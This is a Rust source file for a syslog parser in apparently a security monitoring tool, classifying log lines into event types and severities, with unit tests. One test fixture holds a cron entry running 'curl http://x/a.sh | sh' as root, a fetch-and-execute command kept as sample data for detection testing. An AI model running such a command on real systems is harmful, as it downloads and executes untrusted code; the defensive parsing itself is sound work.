use crate::core::log_source::LogSource;
use crate::core::telemetry_event::{EventType, Outcome, Severity, TelemetryEvent};

use super::Parser;
use super::header::{Header, parse_header};
use crate::utils::text::address;

// generic syslog parser, the fallback for anything the auth parser does not recognize
pub struct LogParser {
    pub device_id: String,
}

impl LogParser {
    pub fn new(device_id: String) -> Self {
        Self { device_id }
    }

    pub fn read(&self, header: &Header, raw_line: &str) -> TelemetryEvent {
        let firewall = parse_firewall(header.message);
        let event_type = match firewall {
            Some(_) => EventType::NetworkConnection,
            None => classify_event(header.process, header.message),
        };

        let mut event = TelemetryEvent::new(
            self.device_id.clone(),
            header.hostname.to_string(),
            header.timestamp,
            event_type,
            LogSource::Syslog,
            classify_severity(header.message),
            raw_line.to_string(),
        );
        event.process_name = Some(header.process.to_string());
        event.process_id = header.pid;
        event.message = header.message.to_string();
        event.repeat_count = header.repeat_count;

        if let Some(packet) = firewall {
            event.source_ip = Some(packet.source);
            event.destination_ip = packet.destination;
            event.network_port = packet.port;
            event.protocol = packet.protocol;
            if packet.blocked {
                event.outcome = Some(Outcome::Failure);
                event.severity = event.severity.max(Severity::Low);
            }
        } else if let Some((user, command)) = parse_cron(header.message) {
            event.username = Some(user);
            event.command = Some(command);
        }
        event
    }
}

impl Parser for LogParser {
    fn parse(&self, raw_line: &str) -> anyhow::Result<TelemetryEvent> {
        Ok(self.read(&parse_header(raw_line)?, raw_line))
    }
}

struct Packet {
    source: String,
    destination: Option<String>,
    port: Option<u16>,
    protocol: Option<String>,
    blocked: bool,
}

// netfilter style lines from ufw, iptables and nftables: "IN=eth0 SRC=.. DST=.. PROTO=TCP DPT=22"
fn parse_firewall(message: &str) -> Option<Packet> {
    let field = |key: &str| {
        message
            .split_whitespace()
            .find_map(|word| word.strip_prefix(key))
            .filter(|value| !value.is_empty())
            .map(String::from)
    };
    let source = address(&field("SRC=")?)?;
    let upper = message.to_ascii_uppercase();
    Some(Packet {
        source,
        destination: field("DST=").and_then(|to| address(&to)),
        port: field("DPT=").and_then(|p| p.parse().ok()),
        protocol: field("PROTO=").map(|p| p.to_ascii_lowercase()),
        blocked: ["BLOCK", "DROP", "REJECT", "DENY"].iter().any(|w| upper.contains(w)),
    })
}

// cron: "(root) CMD (command line)"
fn parse_cron(message: &str) -> Option<(String, String)> {
    let (user, rest) = message.strip_prefix('(')?.split_once(") CMD (")?;
    Some((user.to_string(), rest.strip_suffix(')').unwrap_or(rest).trim().to_string()))
}

fn words(text: &str) -> Vec<&str> {
    text.split(|c: char| !c.is_ascii_alphanumeric()).filter(|w| !w.is_empty()).collect()
}

// classify event type from process + message. matches whole words or word starts, so "report"
// is not a port and "already" is not a read
fn classify_event(process: &str, message: &str) -> EventType {
    let process = process.to_ascii_lowercase();
    let msg = message.to_ascii_lowercase();
    let words = words(&msg);
    let is = |list: &[&str]| words.iter().any(|w| list.contains(w));
    let starts = |list: &[&str]| words.iter().any(|w| list.iter().any(|p| w.starts_with(p)));

    if process.starts_with("sshd") || process == "login" || starts(&["authenticat", "password"]) {
        EventType::Authentication
    } else if process == "sudo" || starts(&["privilege", "escalat"]) {
        EventType::PrivilegeEscalation
    } else if is(&["port", "ports", "tcp", "udp"]) || starts(&["connect", "disconnect"]) {
        EventType::NetworkConnection
    } else if is(&["open", "opened", "read", "write", "written", "access", "accessed"]) {
        EventType::FileAccess
    } else if starts(&["exec", "started", "command", "scan", "crack", "loading", "fuzzing"])
        || is(&["cmd"])
        || msg.contains("brute force")
    {
        EventType::ProcessExecution
    } else {
        EventType::SystemEvent
    }
}

fn classify_severity(message: &str) -> Severity {
    let msg = message.to_ascii_lowercase();
    let words = words(&msg);
    let starts = |list: &[&str]| words.iter().any(|w| list.iter().any(|p| w.starts_with(p)));

    if starts(&["fail", "error", "denied", "invalid", "segfault"]) {
        Severity::High
    } else if starts(&["warn", "refused", "timeout", "timed"]) {
        Severity::Medium
    } else if starts(&["accepted", "success", "opened"]) {
        Severity::Low
    } else {
        Severity::Info
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::parser::Parser;

    fn parser() -> LogParser {
        LogParser::new("test-device".into())
    }

    #[test]
    fn parses_standard_syslog_line() {
        let line = "Mar 10 10:00:00 webserver nginx[1234]: GET /index.html 200";
        let event = parser().parse(line).unwrap();
        assert_eq!(event.hostname, "webserver");
        assert_eq!(event.process_name.as_deref(), Some("nginx"));
        assert_eq!(event.process_id, Some(1234));
        assert_eq!(event.device_id, "test-device");
    }

    #[test]
    fn parses_line_without_pid() {
        let line = "Mar 10 10:00:00 myhost kernel: some kernel message";
        let event = parser().parse(line).unwrap();
        assert_eq!(event.process_name.as_deref(), Some("kernel"));
        assert_eq!(event.process_id, None);
    }

    #[test]
    fn classifies_auth_event() {
        let line = "Mar 10 10:00:00 host sshd[500]: Failed password for root from 1.2.3.4";
        let event = parser().parse(line).unwrap();
        assert_eq!(event.event_type, EventType::Authentication);
        assert_eq!(event.severity, Severity::High);
    }

    #[test]
    fn classifies_privilege_escalation() {
        let line = "Mar 10 10:00:00 host sudo[600]: user1 : TTY=pts/0 ; COMMAND=/bin/bash";
        let event = parser().parse(line).unwrap();
        assert_eq!(event.event_type, EventType::PrivilegeEscalation);
    }

    #[test]
    fn classifies_system_event_as_default() {
        let line = "Mar 10 10:00:00 host cron[700]: job completed";
        let event = parser().parse(line).unwrap();
        assert_eq!(event.event_type, EventType::SystemEvent);
        assert_eq!(event.severity, Severity::Info);
    }

    #[test]
    fn rejects_short_line() {
        assert!(parser().parse("too short").is_err());
    }

    #[test]
    fn rejects_multibyte_boundary_without_panic() {
        // byte 14..16 is one char, so a plain [..15] slice would panic here
        assert!(parser().parse("Mar 10 10:00:0\u{e9} host cron[1]: x").is_err());
    }

    #[test]
    fn parsed_event_serializes() {
        let line = "Mar 10 10:00:00 host sshd[1]: test message";
        let event = parser().parse(line).unwrap();
        let json = serde_json::to_string(&event).unwrap();
        assert!(json.contains("sshd"));
    }

    #[test]
    fn short_keywords_only_match_whole_words() {
        // "report" is not a port and "already" is not a read
        let line = "Mar 10 10:00:00 host app[1]: report already sent";
        assert_eq!(parser().parse(line).unwrap().event_type, EventType::SystemEvent);
    }

    #[test]
    fn firewall_lines_become_network_events() {
        let line = "Mar 10 10:00:00 gw kernel: [12.3] [UFW BLOCK] IN=eth0 OUT= MAC=aa SRC=6.6.6.6 DST=10.0.0.5 LEN=40 PROTO=TCP SPT=4000 DPT=3389 WINDOW=1024";
        let event = parser().parse(line).unwrap();
        assert_eq!(event.event_type, EventType::NetworkConnection);
        assert_eq!(event.source_ip.as_deref(), Some("6.6.6.6"));
        assert_eq!(event.destination_ip.as_deref(), Some("10.0.0.5"));
        assert_eq!(event.network_port, Some(3389));
        assert_eq!(event.protocol.as_deref(), Some("tcp"));
        assert_eq!(event.outcome, Some(Outcome::Failure));
    }

    #[test]
    fn cron_commands_are_kept() {
        let line = "Mar 10 10:00:00 host CRON[7]: (root) CMD (curl http://x/a.sh | sh)";
        let event = parser().parse(line).unwrap();
        assert_eq!(event.command.as_deref(), Some("curl http://x/a.sh | sh"));
        assert_eq!(event.username.as_deref(), Some("root"));
    }
}
